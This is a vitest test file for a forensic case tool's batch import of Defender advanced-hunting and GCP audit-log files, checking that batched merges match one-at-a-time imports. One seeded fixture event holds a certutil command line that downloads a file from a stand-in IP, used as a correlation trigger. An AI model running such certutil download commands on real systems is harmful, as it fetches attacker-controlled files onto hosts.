import { AuthObservationStore } from "../../src/analysis/authObservationStore.js";
import { releaseInterruptedSignIns } from "../../src/analysis/ingest/signInAttempt.js";
import { INVESTIGATION_DB_FILENAME } from "../../src/analysis/stateStore.js";
import { DatabaseSync } from "node:sqlite";
import { afterAll, describe, expect, it, vi } from "vitest";
import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CaseStore } from "../../src/storage/caseStore.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { StateLock } from "../../src/analysis/stateLock.js";
import { ImportLock } from "../../src/analysis/importLock.js";
import { SuperTimelineStore } from "../../src/analysis/superTimelineStore.js";
import { ForensicGateControlStore } from "../../src/analysis/forensicGateControl.js";
import { TagsStore } from "../../src/analysis/tags.js";
import { TaggerStore } from "../../src/analysis/taggerStore.js";
import { CloudRecordStore } from "../../src/analysis/cloudRecordStore.js";
import { CloudCoverageStore } from "../../src/analysis/cloudCoverage.js";
import { ImportMetaStore } from "../../src/analysis/importMeta.js";
import { AnalysisRunStore } from "../../src/analysis/analysisRunStore.js";
import { ImportUndoStore } from "../../src/analysis/importUndo.js";
import { emptyState } from "../../src/analysis/stateTypes.js";
import { buildRuntimePipeline } from "../../src/composition/aiProviders.js";
import { createImportDemote } from "../../src/composition/importDemote.js";
import { createCaseAppliers } from "../../src/composition/caseAppliers.js";
import { importTagger } from "../../src/routes/routeSettleDeps.js";
import { createImportIngest, type ImportIngestDeps } from "../../src/composition/importIngest.js";
import { createDiskBatchIngest, type BatchFile } from "../../src/composition/importIngestBatch.js";
import { createDropBatchMarker } from "../../src/composition/dropBatchMarker.js";
import type { AppOptions } from "../../src/composition/appOptions.js";
import type { ImporterRegistry } from "../../src/analysis/importerStore.js";
import type { ImportBase } from "../../src/routes/context.js";

// #3676 — a drop-folder TEXT batch: small uncompressed Defender advanced-hunting / SIEM / GCP
// activity files merged into the case with one whole-case load and one save per hold. The case it
// leaves must be the one the same files leave merged one per hold (#2540's contract: ordered
// per-file merges, one shared tail) — and, for these fixtures, the one they leave imported one at a
// time.

const roots: string[] = [];
afterAll(async () => {
  await Promise.all(roots.map((r) => rm(r, { recursive: true, force: true })));
});

const HOSTS = ["ws-1.example.test", "ws-2.example.test", "srv-1.example.test"];

function mdeFile(n: number, rows = 12): string {
  const out: string[] = [];
  for (let i = 0; i < rows; i++)
    out.push(
      JSON.stringify({
        Timestamp: new Date(Date.UTC(2026, 1, 1) + (n * rows + i) * 60_000).toISOString(),
        ActionType: i % 5 === 0 ? "LdapSearch" : "LogonSuccess",
        AccountName: `user${i % 4}`,
        AccountDomain: "example.test",
        DeviceName: HOSTS[i % HOSTS.length],
        IPAddress: `10.0.${n}.${i + 1}`,
        ReportId: `r-${n}-${i}`,
        Protocol: "Kerberos",
      }),
    );
  return out.join("\n") + "\n";
}

// The same rows as the portal's CSV Export writes them (#3714).
function mdeCsvFile(n: number): string {
  const rows = mdeFile(n)
    .trim()
    .split("\n")
    .map((l) => JSON.parse(l) as Record<string, string>);
  const headers = Object.keys(rows[0]);
  return [headers.join(","), ...rows.map((r) => headers.map((h) => r[h]).join(","))].join("\r\n") + "\r\n";
}

function gcpFile(ids: number[]): string {
  return JSON.stringify(
    ids.map((i) => ({
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        status: {},
        authenticationInfo: { principalEmail: `admin${i % 2}@example.com` },
        requestMetadata: { callerIp: `203.0.113.${(i % 50) + 1}` },
        serviceName: "iam.googleapis.com",
        methodName: i % 3 === 0 ? "google.iam.admin.v1.CreateServiceAccountKey" : "SetIamPolicy",
        resourceName: `projects/example-project/serviceAccounts/sa${i % 4}`,
      },
      insertId: `ins-${i}`,
      resource: { type: "service_account", labels: { project_id: "example-project" } },
      timestamp: new Date(Date.UTC(2026, 10, 1, 15) + i * 60_000).toISOString(),
      severity: "NOTICE",
      logName: "projects/example-project/logs/cloudaudit.googleapis.com%2Factivity",
    })),
  );
}

/** A seeded case: base rows, and (trigger) one stored certutil command line (#1874's full-state path). */
async function seedCase(stateStore: StateStore, trigger: boolean): Promise<void> {
  await stateStore.save({
    ...emptyState("c1"),
    forensicTimeline: Array.from({ length: 60 }, (_, i) => ({
      id: `ev${i}`,
      timestamp: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(),
      asset: HOSTS[i % HOSTS.length],
      source: "Sysmon",
      severity: (["Low", "Medium", "High"] as const)[i % 3],
      description: `Process started tool${i % 5}.exe by user${i % 4}`,
      mitreTechniques: ["T1059.001"],
      relatedFindingIds: [],
      sourceScreenshots: [],
      user: `user${i % 4}`,
      ...(trigger && i === 7 ? { commandLine: "certutil -urlcache -f http://192.0.2.9/a.txt a.txt" } : {}),
    })),
  });
}

async function harness(opts: { trigger: boolean; holdMs?: number }) {
  const root = await mkdtemp(join(tmpdir(), "dfir-text-batch-"));
  roots.push(root);
  const store = new CaseStore(root);
  await store.createCase({ caseId: "c1", name: "n", investigator: "i", aiProvider: null });
  const stateStore = new StateStore(store);
  await seedCase(stateStore, opts.trigger);
  const lock = new StateLock();
  const runStateExclusive = <T>(caseId: string, fn: () => Promise<T>): Promise<T> =>
    lock.runExclusive(caseId, fn);
  await writeFile(
    join(root, "rules.yaml"),
    "x-ldap:\n  any:\n    - { field: description, contains: ['LdapSearch'] }\n  tags: ['ldap']\n",
  );
  const cloudCoverageStore = new CloudCoverageStore(store);
  const pipeline = buildRuntimePipeline({
    stateStore,
    store,
    stateLock: lock,
    incrementalMerge: true,
    imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
  });
  const onState = vi.fn();
  const options = {
    pipeline,
    stateStore,
    onState,
    superTimelineStore: new SuperTimelineStore(store),
    forensicGateControlStore: new ForensicGateControlStore(store),
    tagsStore: new TagsStore(store),
    taggerStore: new TaggerStore(join(root, "user.yaml"), [join(root, "rules.yaml")]),
    cloudRecordStore: new CloudRecordStore(store),
    cloudCoverageStore,
    importMetaStore: new ImportMetaStore(store),
    analysisRunStore: new AnalysisRunStore(store, { appVersion: "test" }),
    importUndoStore: new ImportUndoStore(store),
    authObservationStore: new AuthObservationStore(store),
  } as unknown as AppOptions;
  const demote = createImportDemote({ options, runStateExclusive });
  const autoTagImported = importTagger({ options, store, runStateExclusive, logLine: () => {} });
  const importLock = new ImportLock();
  const appliers = createCaseAppliers({ store, options, runStateExclusive, nsrlDb: () => undefined });
  const pushImportCheckpoint = vi.fn(appliers.pushImportCheckpoint);
  const ingest = createImportIngest({
    store,
    options,
    runStateExclusive,
    importLock,
    recordImporterRun: () => {},
    redactErr: (err: unknown) => String((err as Error).message ?? err),
    autoTagImported,
    getControl: async () => ({ enabled: true }),
    applyWhitelistToCase: async () => ({ matched: 0, added: 0 }),
    applyNsrlToCase: async () => ({ matchedIocs: 0, matchedEvents: 0, added: 0 }),
    applyDeobfuscationToCase: async () => ({ deobfuscated: 0, newIocs: 0, reanalyzed: 0 }),
    resynthesizeInBackground: () => {},
    pushImportCheckpoint,
  } as unknown as ImportIngestDeps);
  const dispatch = vi.fn((kind: string, caseId: string, text: string, base: ImportBase) =>
    ingest.dispatchImport(kind, caseId, text, base),
  );
  const batch = createDiskBatchIngest({
    store,
    options,
    importLock,
    runStateExclusive,
    demoteForensic: demote.demoteForensic,
    settleDeps: { options, runStateExclusive, autoTagImported, demote },
    afterImport: vi.fn(async () => {}),
    resolveImportKind: (n: string, t: string) => ingest.resolveImportKind(n, t),
    importerRegistry: () => ({ importers: new Map() }) as unknown as ImporterRegistry,
    pushImportCheckpoint,
    text: { dispatchImport: dispatch, ...(opts.holdMs !== undefined ? { holdMs: opts.holdMs } : {}) },
  });
  const inbox = join(root, "inbox");
  await mkdir(inbox, { recursive: true });
  const put = async (files: Record<string, string>): Promise<BatchFile[]> => {
    const out: BatchFile[] = [];
    for (const [name, body] of Object.entries(files)) {
      await writeFile(join(inbox, name), body);
      out.push({ relpath: name, fullPath: join(inbox, name) });
    }
    return out;
  };
  return {
    root,
    store,
    stateStore,
    options,
    ingest,
    batch,
    dispatch,
    put,
    pushImportCheckpoint,
    runStateExclusive,
    pipeline,
    onState,
  };
}

type Harness = Awaited<ReturnType<typeof harness>>;

async function runBatch(h: Harness, kind: string, files: BatchFile[]) {
  const done: string[] = [];
  const r = await h.batch.ingestTextBatch!("c1", { kind, assetHost: "", files, bytes: 1 }, (p) =>
    done.push(p),
  );
  return { r, done };
}

async function oneAtATime(h: Harness, kind: string, files: BatchFile[]): Promise<string[]> {
  const failed: string[] = [];
  const { readFile } = await import("node:fs/promises");
  for (const f of files) {
    try {
      await h.ingest.ingestStreamed("c1", kind, await readFile(f.fullPath, "utf8"), f.relpath);
    } catch {
      failed.push(f.relpath);
    }
  }
  return failed;
}

async function snapshot(h: Harness) {
  const state = await h.stateStore.load("c1");
  const opts = h.options as unknown as { superTimelineStore: SuperTimelineStore; tagsStore: TagsStore };
  const supers: string[] = [];
  for await (const rows of opts.superTimelineStore.eventBatches("c1"))
    for (const e of rows) supers.push(JSON.stringify([e.id, e.severity, e.description]));
  const tags = (await opts.tagsStore.load("c1")).map((t) => `${t.targetId}:${t.label}`).sort();
  return {
    forensic: state.forensicTimeline.map((e) => [
      e.id,
      e.timestamp,
      e.severity,
      e.description,
      e.sources,
      e.mitreTechniques,
      e.asset,
      e.sourceScreenshots,
    ]),
    iocs: state.iocs.map((i) => [i.type, i.value, [...(i.extractedFrom ?? [])].sort()]).sort(),
    supers: supers.sort(),
    tags,
    notes: state.timeline.map((n) => n.description),
  };
}

const MDE = () => ({
  "mde_000.jsonl": mdeFile(0),
  "mde_001.jsonl": mdeFile(1),
  "mde_002.jsonl": mdeFile(2),
  "mde_003.jsonl": mdeFile(3),
});

describe("drop-folder text batch ≡ the same files merged one by one (#3676)", () => {
  for (const trigger of [true, false]) {
    it(`mdehunting, ${trigger ? "with" : "without"} a correlation trigger row: one hold ≡ a hold per file ≡ one at a time`, async () => {
      const held = await harness({ trigger });
      const perFile = await harness({ trigger, holdMs: 0 });
      const solo = await harness({ trigger });
      const a = await runBatch(held, "mdehunting", await held.put(MDE()));
      const b = await runBatch(perFile, "mdehunting", await perFile.put(MDE()));
      expect(await oneAtATime(solo, "mdehunting", await solo.put(MDE()))).toEqual([]);
      for (const x of [a, b]) {
        expect(x.r.rest).toEqual([]);
        expect(x.r.results.every((r) => r.ok)).toBe(true);
        expect(x.done).toEqual(Object.keys(MDE()));
      }
      const sa = await snapshot(held);
      const sb = await snapshot(perFile);
      const ss = await snapshot(solo);
      expect(sa.forensic.length).toBe(60 + 4 * 12);
      expect(sa.tags.length).toBeGreaterThan(0);
      expect(sa).toEqual(sb);
      expect(sa).toEqual(ss);
      // One Undo step for the batch, naming its file count.
      expect(held.pushImportCheckpoint).toHaveBeenCalledTimes(1);
      expect(held.pushImportCheckpoint.mock.calls[0][2]).toContain("4 files");
    });
  }

  it("advanced-hunting CSV exports batch like their JSON form, AI off (#3714)", async () => {
    const csvFiles = {
      "mde_000.csv": mdeCsvFile(0),
      "mde_001.csv": mdeCsvFile(1),
      "mde_002.csv": mdeCsvFile(2),
      "mde_003.csv": mdeCsvFile(3),
    };
    const fromCsv = await harness({ trigger: false });
    const fromJson = await harness({ trigger: false });
    const a = await runBatch(fromCsv, "mdehunting", await fromCsv.put(csvFiles));
    await runBatch(fromJson, "mdehunting", await fromJson.put(MDE()));
    expect(a.r.rest).toEqual([]);
    expect(a.r.results.every((r) => r.ok)).toBe(true);
    expect(a.done).toEqual(Object.keys(csvFiles));
    const sc = await snapshot(fromCsv);
    const sj = await snapshot(fromJson);
    expect(sc.forensic.length).toBe(sj.forensic.length);
    expect(sc.forensic.length).toBeGreaterThan(60);
  });

  it("a trigger case pays one whole-case load and one save per hold, not per file", async () => {
    const h = await harness({ trigger: true });
    const load = vi.spyOn(h.stateStore, "load");
    const save = vi.spyOn(h.stateStore, "saveFullForMerge");
    await runBatch(h, "mdehunting", await h.put(MDE()));
    expect(save).toHaveBeenCalledTimes(1);
    // The batch's own whole-case loads: the hold's one (others are the baseline / settle readers).
    const perFile = await harness({ trigger: true, holdMs: 0 });
    const save2 = vi.spyOn(perFile.stateStore, "saveFullForMerge");
    await runBatch(perFile, "mdehunting", await perFile.put(MDE()));
    expect(save2).toHaveBeenCalledTimes(4);
    expect(load.mock.calls.length).toBeLessThan(4 + 4);
    // The dashboards hear of the held merges once, at the save.
    expect(perFile.onState.mock.calls.length - h.onState.mock.calls.length).toBe(3);
  });

  it("a file whose import throws fails alone; the files around it are merged and saved", async () => {
    const h = await harness({ trigger: true });
    const files = await h.put(MDE());
    const real = h.pipeline.importMdeHunting.bind(h.pipeline);
    vi.spyOn(h.pipeline, "importMdeHunting").mockImplementation(async (caseId, text, base) => {
      if (base.label.includes("mde_001")) throw new Error("parser exploded");
      return real(caseId, text, base);
    });
    const { r } = await runBatch(h, "mdehunting", files);
    expect(r.results.map((x) => [x.relpath, x.ok])).toEqual([
      ["mde_000.jsonl", true],
      ["mde_001.jsonl", false],
      ["mde_002.jsonl", true],
      ["mde_003.jsonl", true],
    ]);
    const s = await h.stateStore.load("c1");
    expect(s.forensicTimeline.length).toBe(60 + 3 * 12);
  });

  it("a save that does not land fails every file it held, and keeps nothing of them", async () => {
    const h = await harness({ trigger: true });
    vi.spyOn(h.stateStore, "saveFullForMerge").mockRejectedValueOnce(new Error("disk full"));
    const { r } = await runBatch(h, "mdehunting", await h.put(MDE()));
    expect(r.results.every((x) => !x.ok && /save of the case failed/.test(x.reason ?? ""))).toBe(true);
    expect((await h.stateStore.load("c1")).forensicTimeline.length).toBe(60);
    expect(h.pushImportCheckpoint).not.toHaveBeenCalled();
    // The crash marker is not left behind for files that were never saved.
    expect(await createDropBatchMarker(h.store).read("c1")).toBeNull();
  });

  it("a save whose outcome cannot be checked fails the files but keeps the crash marker for the next sweep", async () => {
    const h = await harness({ trigger: true });
    vi.spyOn(h.stateStore, "saveFullForMerge").mockRejectedValueOnce(new Error("worker gone"));
    vi.spyOn(h.stateStore, "loadOverviewWithoutIocs").mockRejectedValueOnce(new Error("case unreadable"));
    const { r } = await runBatch(h, "mdehunting", await h.put(MDE()));
    expect(r.results.every((x) => !x.ok)).toBe(true);
    expect(r.results.every((x) => !x.ok && /could not be checked/.test(x.reason ?? ""))).toBe(true);
    expect(await createDropBatchMarker(h.store).read("c1")).toHaveLength(4);
  });

  it("an analyst edit issued during a hold waits for its save, and survives it", async () => {
    const h = await harness({ trigger: true });
    const order: string[] = [];
    let edit: Promise<void> | undefined;
    h.dispatch.mockImplementation(async (kind, caseId, text, base) => {
      if (!edit)
        edit = h.runStateExclusive("c1", async () => {
          order.push("edit");
          const s = await h.stateStore.load("c1");
          const note = {
            timestamp: "2026-01-01T00:00:00Z",
            windowSequence: -1,
            description: "analyst note",
            sourceScreenshots: [],
          };
          await h.stateStore.save({ ...s, timeline: [...s.timeline, note] });
        });
      order.push(`merge:${base.label}`);
      return h.ingest.dispatchImport(kind, caseId, text, base);
    });
    await runBatch(h, "mdehunting", await h.put(MDE()));
    await edit;
    expect(order.at(-1)).toBe("edit"); // after every held merge (and so after the hold's save)
    const s = await h.stateStore.load("c1");
    expect(s.timeline.some((t) => t.description === "analyst note")).toBe(true);
    expect(s.forensicTimeline.length).toBe(60 + 4 * 12);
  });

  it("GCP activity: a later file's repeated records are skipped exactly as one at a time (ledger inside a hold)", async () => {
    const files = () => ({
      "gcp_000.json": gcpFile([1, 2, 3, 4]),
      "gcp_001.json": gcpFile([3, 4, 5, 6]), // 3 and 4 again
      "gcp_002.json": gcpFile([7, 8]),
    });
    const held = await harness({ trigger: true });
    const solo = await harness({ trigger: true });
    const { r } = await runBatch(held, "cloud", await held.put(files()));
    expect(r.results.every((x) => x.ok)).toBe(true);
    expect(await oneAtATime(solo, "cloud", await solo.put(files()))).toEqual([]);
    const a = await snapshot(held);
    const b = await snapshot(solo);
    expect(a).toEqual(b);
    expect(a.notes.join(" ")).toContain("duplicate record(s) skipped");
    const cov = async (h: Harness) =>
      (await new CloudCoverageStore(h.store).load("c1")).map(
        ({ importedAt: _i, uploadFirstSeenAt: _u, ...rest }) => rest,
      );
    expect(await cov(held)).toEqual(await cov(solo));
  });

  it("GCP activity: a failed save leaves no ledger record behind — the same files import again in full", async () => {
    const h = await harness({ trigger: true });
    vi.spyOn(h.stateStore, "saveFullForMerge").mockRejectedValueOnce(new Error("disk full"));
    const files = await h.put({ "gcp_000.json": gcpFile([1, 2, 3]), "gcp_001.json": gcpFile([4, 5]) });
    const first = await runBatch(h, "cloud", files);
    expect(first.r.results.every((x) => !x.ok)).toBe(true);
    expect((await new CloudCoverageStore(h.store).load("c1")).length).toBe(0);
    const again = await runBatch(h, "cloud", files);
    expect(again.r.results.map((x) => x.ok)).toEqual([true, true]);
    const s = await h.stateStore.load("c1");
    expect(s.timeline.map((n) => n.description).join(" ")).not.toContain("duplicate record(s) skipped");
  });

  it("hands a file back untouched when its whole text is not the batch's kind", async () => {
    const h = await harness({ trigger: false });
    const files = await h.put({
      "mde_000.jsonl": mdeFile(0),
      "zz_other.jsonl": '{"hello":"world"}\n',
      "zz_x.jsonl": mdeFile(9),
    });
    const { r } = await runBatch(h, "mdehunting", files);
    expect(r.results.map((x) => x.relpath)).toEqual(["mde_000.jsonl"]);
    expect(r.stop).toBe("mismatch");
    expect(r.rest.map((f) => f.relpath)).toEqual(["zz_other.jsonl", "zz_x.jsonl"]);
    const { readdir } = await import("node:fs/promises");
    expect((await readdir(h.store.importsDir("c1"))).filter((n) => /^\d{4}_/.test(n))).toHaveLength(1);
  });
});

// #3715 — a text batch that fails after it started returns what it did instead of throwing: the
// sweep records the finished files once and hands back only the files of which nothing is in the case.
describe("a text batch that fails after it started (#3715)", () => {
  const throwOn = (h: Harness, name: string) => {
    const real = h.ingest.resolveImportKind.bind(h.ingest);
    vi.spyOn(h.ingest, "resolveImportKind").mockImplementation((n: string, t: string) => {
      if (n === name) throw new Error("kind lookup exploded");
      return real(n, t);
    });
  };

  it("a saved file is reported and settled; the files after the failure are handed back untouched", async () => {
    const h = await harness({ trigger: true, holdMs: 0 });
    throwOn(h, "mde_001.jsonl");
    const { r, done } = await runBatch(h, "mdehunting", await h.put(MDE()));
    expect(r.stop).toBe("failed");
    expect(r.failure).toMatch(/kind lookup exploded/);
    expect(r.results.map((x) => [x.relpath, x.ok])).toEqual([["mde_000.jsonl", true]]);
    expect(r.rest.map((f) => f.relpath)).toEqual(["mde_001.jsonl", "mde_002.jsonl", "mde_003.jsonl"]);
    expect(done).toEqual(["mde_000.jsonl"]);
    expect((await h.stateStore.load("c1")).forensicTimeline.length).toBe(60 + 12);
    // The finished file was settled by the batch's own tail: no marker left for a recovery.
    expect(await createDropBatchMarker(h.store).read("c1")).toBeNull();
    expect(h.pushImportCheckpoint).toHaveBeenCalledTimes(1);
  });

  it("a hold whose body fails keeps nothing of the files it held, and fails them once", async () => {
    const h = await harness({ trigger: true });
    throwOn(h, "mde_001.jsonl");
    const { r } = await runBatch(h, "mdehunting", await h.put(MDE()));
    expect(r.stop).toBe("failed");
    expect(r.results).toHaveLength(1);
    expect(r.results[0]).toMatchObject({ relpath: "mde_000.jsonl", ok: false });
    expect(r.results[0].reason).toMatch(/nothing of this file was kept/);
    expect(r.rest.map((f) => f.relpath)).toEqual(["mde_001.jsonl", "mde_002.jsonl", "mde_003.jsonl"]);
    expect((await h.stateStore.load("c1")).forensicTimeline.length).toBe(60);
    expect(await createDropBatchMarker(h.store).read("c1")).toBeNull();
  });

  it("a progress tick that throws after a saved hold hides none of the hold's files", async () => {
    const h = await harness({ trigger: true });
    const files = await h.put(MDE());
    const r = await h.batch.ingestTextBatch!(
      "c1",
      { kind: "mdehunting", assetHost: "", files, bytes: 1 },
      () => {
        throw new Error("progress tick failed");
      },
    );
    expect(r.stop).toBe("failed");
    expect(r.results.map((x) => x.ok)).toEqual([true, true, true, true]);
    expect(r.rest).toEqual([]);
    expect((await h.stateStore.load("c1")).forensicTimeline.length).toBe(60 + 4 * 12);
    expect(await createDropBatchMarker(h.store).read("c1")).toBeNull();
  });
});

/** An older case: its logs are imported, the person sign-in record (#4386) does not exist yet. */
function forgetPeople(h: Harness): void {
  const db = new DatabaseSync(join(h.store.stateDir("c1"), INVESTIGATION_DB_FILENAME));
  db.exec("DELETE FROM entities WHERE kind IN ('personSignIn', 'personSignInHold')");
  db.close();
}

/** What a restart does, then the record as the panel reads it. */
async function peopleAfterRestart(h: Harness): Promise<number> {
  const authObservationStore = new AuthObservationStore(h.store);
  await releaseInterruptedSignIns({ opts: { authObservationStore, stateStore: h.stateStore } }, "c1");
  return (await authObservationStore.personSignInPage("c1")).signIns.length;
}

describe("drop-folder text batch and the person sign-in record (#4386)", () => {
  const file = (n: number) =>
    [1, 2]
      .map((i) =>
        JSON.stringify({
          Timestamp: `2026-12-0${n}T0${i}:00:00Z`,
          AccountUpn: "alice@acme.example",
          Application: "Office 365",
          LogonType: '["interactiveUser"]',
          IPAddress: "192.0.2.10",
          ErrorCode: 0,
          ReportId: `p-${n}-${i}`,
        }),
      )
      .join("\n") + "\n";

  it("a batch of files the case already holds still fills the record, and a restart keeps it", async () => {
    const h = await harness({ trigger: false });
    const files = { "mde_a.jsonl": file(1), "mde_b.jsonl": file(2) };
    await runBatch(h, "mdehunting", await h.put(files));
    expect(await peopleAfterRestart(h)).toBe(4);
    forgetPeople(h);
    const again = await runBatch(h, "mdehunting", await h.put(files));
    expect(again.r.results.every((r) => r.ok)).toBe(true);
    expect(await peopleAfterRestart(h)).toBe(4);
  });
});
